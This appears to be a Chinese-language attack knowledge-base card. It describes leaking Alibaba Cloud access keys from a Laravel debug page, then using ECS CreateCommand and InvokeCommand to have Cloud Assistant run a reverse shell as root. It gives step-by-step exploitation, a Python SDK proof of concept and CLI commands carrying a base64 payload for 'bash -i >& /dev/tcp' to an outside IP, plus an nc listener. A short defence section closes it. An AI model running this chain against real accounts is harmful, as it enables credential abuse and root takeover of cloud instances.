---
id: cloud-cloud-iam-aliyun-ak-ecs-create-invoke-command-reverse-shell
title: Laravel 调试页泄露阿里云 AK/SK 后调 ECS CreateCommand + InvokeCommand：云助手以 root 在实例上执行 base64 反弹 shell
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: aliyun-ak-ecs-create-invoke-command-reverse-shell
tags:
- aliyun
- ecs
- accesskey
- cloud-assistant
- runcommand
- laravel
- debug-leak
- reverse-shell
- cloud-iam
- post-exploitation
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V981
  verified_at: '2026-11-20T23:41:55+08:00'
  notes: 已对照原文与全部17张图片核对：04 Symfony dump 泄露 ALI_ACCESS_ID/ALI_ACCESS_KEY、05 行云管家实例枚举、08/10 CreateCommand(RunShellScript) 与 base64 CommandContent、09 反弹命令 base64、13 返回 CommandId、14/15 InstanceId、16 返回 InvokeId、17 nc 收到 root(/root) shell，均与卡片一致；PoC 为按 SDK 结构整理的最小示例（base64 解码已核对），未实际调用阿里云 API 验证各 setter 名称；未执行文中命令、未访问目标。
url: /docs/cloud/cloud-iam/cloud-cloud-iam-aliyun-ak-ecs-create-invoke-command-reverse-shell/
draft: false
kb_aliases:
- ECS CreateCommand InvokeCommand
- 阿里云云助手执行命令
- ALI_ACCESS_ID ALI_ACCESS_KEY 泄露
- Laravel APP_DEBUG 环境变量泄露
- 云 API 反弹 shell
- RunShellScript
- 云控制面命令执行
---

## 一句话结论

当 Laravel 站点 `APP_DEBUG=true` 且向只接受 GET 的路由发 POST 等方式触发异常时，Symfony 异常页的 Environment Variables 会泄露 `.env` 中的 `ALI_ACCESS_ID`/`ALI_ACCESS_KEY`（以及其它凭据）；用这对阿里云 AK/SK 调 ECS OpenAPI：先 `CreateCommand`（`Type=RunShellScript`、`CommandContent` 为反弹 shell 命令的 base64）拿到 CommandId，再 `InvokeCommand` 指定 RegionId/CommandId/InstanceId，云助手（Cloud Assistant）就会在目标实例上以 root 执行命令，反弹回一个 root shell。

## 原理

- **Laravel 调试页泄露环境变量**：`APP_DEBUG=true` 时未处理异常会渲染详细异常页（Whoops/Ignition/Symfony 风格），其中包含 request/server/environment 变量。直接访问 `/env` 可能 404，但只要制造一个异常（例如对只接受 GET 的首页发 POST，触发 MethodNotAllowedHttpException），页面就会把 `ALI_ACCESS_ID`、`ALI_ACCESS_KEY` 等 `.env` 键值以 dump 形式输出；这些键名就是应用读取云凭据时使用的环境变量。
- **AK/SK 是 API 身份**：阿里云 AccessKey 可直接调用 OpenAPI。若该 AK 属于主账号或拥有 `ecs:CreateCommand`/`ecs:InvokeCommand`（或 `ecs:RunCommand`）等权限，攻击者就获得了控制面命令执行能力，无需拿到实例 SSH/密码，也无需目标主动出网到攻击者的某个端口。
- **云助手是控制面到主机的执行通道**：`CreateCommand` 在账号下创建一条命令（`Type=RunShellScript`，`CommandContent` 按 API 要求填脚本的 base64），返回 `CommandId`；`InvokeCommand` 把该命令下发到指定 `InstanceId`。实例内的云助手 agent 轮询拉取并执行，默认以 root（Windows 为 SYSTEM）运行，因此反弹 shell 直接是 root。
- **为什么用 base64**：`CommandContent` 本身要求 base64 编码的脚本，既满足 API 格式，也避免命令中的空格、重定向符、引号在传输/解析时被破坏。反弹命令 `bash -i >& /dev/tcp/<ip>/<port> 0>&1` 编码后即可直接填入。
- **为什么可行**：这是云厂商设计的管理功能，权限校验只在 API 层——拿到高权限 AK/SK 等于拿到账号内所有实例的命令执行权；实例无需开放任何入站端口，也不要求与攻击者网络互通（反弹方向由实例发起）。
- **边界**：实例必须安装并运行云助手 agent（官方镜像默认有，`aliyun-service`）；AK 必须有所需 RAM 权限且实例在调用 Region 内；`CreateCommand`/`InvokeCommand` 的 RegionId 与实例所在区域要一致；若 AK 是受限 RAM 子账号、云助手离线或被安全组/主机防火墙阻断出站，则反弹失败（但可换写入文件、DNS/HTTP 外带等命令）。

## 触发条件

- 目标 Laravel 应用 `APP_DEBUG=true`，异常页输出环境变量；`.env` 中存有阿里云 `ALI_ACCESS_ID`/`ALI_ACCESS_KEY`（或其它云厂商等价凭据）。
- 该 AK/SK 具备 ECS 命令执行类权限（`CreateCommand`/`InvokeCommand`/`RunCommand`），或拥有足够权限的其它云 API。
- 目标 ECS 实例已安装并运行云助手 agent；攻击者能调用公网 OpenAPI（或通过代理）。
- 攻击者有一个可接收反弹连接的监听端（或改用写文件/外带等无需回连的命令）。

## 利用步骤

1. 识别 Laravel 站点（默认欢迎页/`X-Powered-By`/路由特征），尝试 `/env` 等常见泄露路径；直接访问失败后，抓一个正常 GET 请求改成 POST 发送（或请求不存在的路由）触发异常，检查响应中的调试页。
2. 在异常页 Environment Variables / dump 区域找到 `ALI_ACCESS_ID`、`ALI_ACCESS_KEY`，连同其它泄露的 DB/Redis/OSS 凭据一并记录。
3. 验证 AK 权限：用阿里云 CLI/OpenAPI Explorer 调 `DescribeInstances`（或直接进控制台/行云管家类工具）枚举实例，拿到目标 `InstanceId` 与 RegionId；注意不要做重置密码等敏感操作。
4. 在攻击机生成反弹 shell 的 base64：`echo "bash -i >& /dev/tcp/<攻击IP>/<端口> 0>&1" | base64`。
5. 调 `CreateCommand`：RegionId 填实例所在地域，`Type=RunShellScript`，`CommandContent` 填上一步 base64，`Name` 随意；用泄露的 AK/SK 执行，记录返回的 `CommandId`。
6. 调 `InvokeCommand`：RegionId 同上，`CommandId` 填返回值，`InstanceId` 填目标实例；执行后云助手在实例内运行命令。
7. 攻击机 `nc -lvp <端口>` 监听，收到连接后确认 `whoami`（通常 root）。

## PoC

```python
import json
from aliyunsdkcore.client import AcsClient
from aliyunsdkecs.request.v20140526.CreateCommandRequest import CreateCommandRequest
from aliyunsdkecs.request.v20140526.InvokeCommandRequest import InvokeCommandRequest

AK, SK, REGION = "<ALI_ACCESS_ID>", "<ALI_ACCESS_KEY>", "cn-beijing"
client = AcsClient(AK, SK, REGION)

# 1) 创建 RunShellScript 命令，内容为反弹 shell 的 base64
#    echo "bash -i >& /dev/tcp/1.2.3.4/2333 0>&1" | base64
req = CreateCommandRequest()
req.set_RegionId(REGION)
req.set_Name("ceshi")
req.set_Type("RunShellScript")
req.set_CommandContent("YmFzaCAtaSA+JiAvZGV2L3RjcC8xLjIuMy40LzIzMzMgMD4mMQo=")
resp = json.loads(client.do_action_with_exception(req))
command_id = resp["CommandId"]
print("CommandId:", command_id)

# 2) 下发到目标实例（InstanceId 需先 DescribeInstances 枚举）
inv = InvokeCommandRequest()
inv.set_RegionId(REGION)
inv.set_CommandId(command_id)
inv.set_InstanceId(["i-xxxxxxxx"])
print(client.do_action_with_exception(inv))
```

等价 CLI 思路：

```bash
aliyun ecs CreateCommand --RegionId cn-beijing --Name ceshi --Type RunShellScript \
  --CommandContent YmFzaCAtaSA+JiAvZGV2L3RjcC8xLjIuMy40LzIzMzMgMD4mMQo=
aliyun ecs InvokeCommand --RegionId cn-beijing --CommandId c-xxxxxxxx --InstanceId.1 i-xxxxxxxx
```

攻击机先执行 `nc -lvp 2333`；InvokeCommand 成功后应收到 root 反弹 shell（原文截图在 `/root` 下 `whoami` 为 root）。

## 变体与关联

- **RunCommand 一步到位**：ECS API 里还有 `RunCommand`，可在一次调用里创建并下发命令，省去拿 CommandId 的步骤；权限与云助手依赖相同。
- **实例枚举**：`DescribeInstances`/控制台/行云管家类聚合工具都能拿 InstanceId；若 AK 有控制台权限也可直接登录控制台看机器，但重置密码等操作更敏感、易触发告警。
- **其它云同构手法**：腾讯云 CVM 的 `RunCommand` 云助手同样可在实例内执行命令并进一步读 CAM 元数据（[[cloud-metadata-cvm-command-exec-cam-credential]]）；AWS 侧对应 SSM `SendCommand`。
- **AK 权限不满足 ECS 时**：转其它云 API 接管路径，如阿里云 AK 接管 RDS（[[cloud-cloud-iam-aliyun-ak-rds-public-connection-whitelist-takeover]]）或 OSS 桶。
- **入口变体**：任何把云 AK/SK 放进 Web 环境变量并开启详细报错的框架都可能泄露（PHP 的 Whoops/Ignition、ThinkPHP 的 debug 异常页等，参见 [[web-php-framework-thinkphp-debug-sql-error-env-credential-leak]]）；本卡重点在泄露后的云 API 命令执行链。

## 检测与防御

- 生产环境关闭 `APP_DEBUG`，异常页统一返回通用错误；`.env` 不进入 Web 根目录可读范围，敏感凭据不入库到 Web 进程环境变量。
- 云上使用 RAM 角色/STS 临时凭据代替长期 AK/SK，最小权限：业务应用不应拥有 `ecs:CreateCommand`/`InvokeCommand`/`RunCommand` 等命令执行权限。
- 开启 ActionTrail 并告警 `CreateCommand`/`InvokeCommand`/`RunCommand` 的异常调用（新 IP、非控制台 UA、批量实例）；定期轮换并扫描代码仓库/环境中的 AK。
- 主机侧监控云助手命令执行与反弹 shell 特征（bash 的 `/dev/tcp`、异常出站连接）；限制实例出站，云助手命令审计留存。
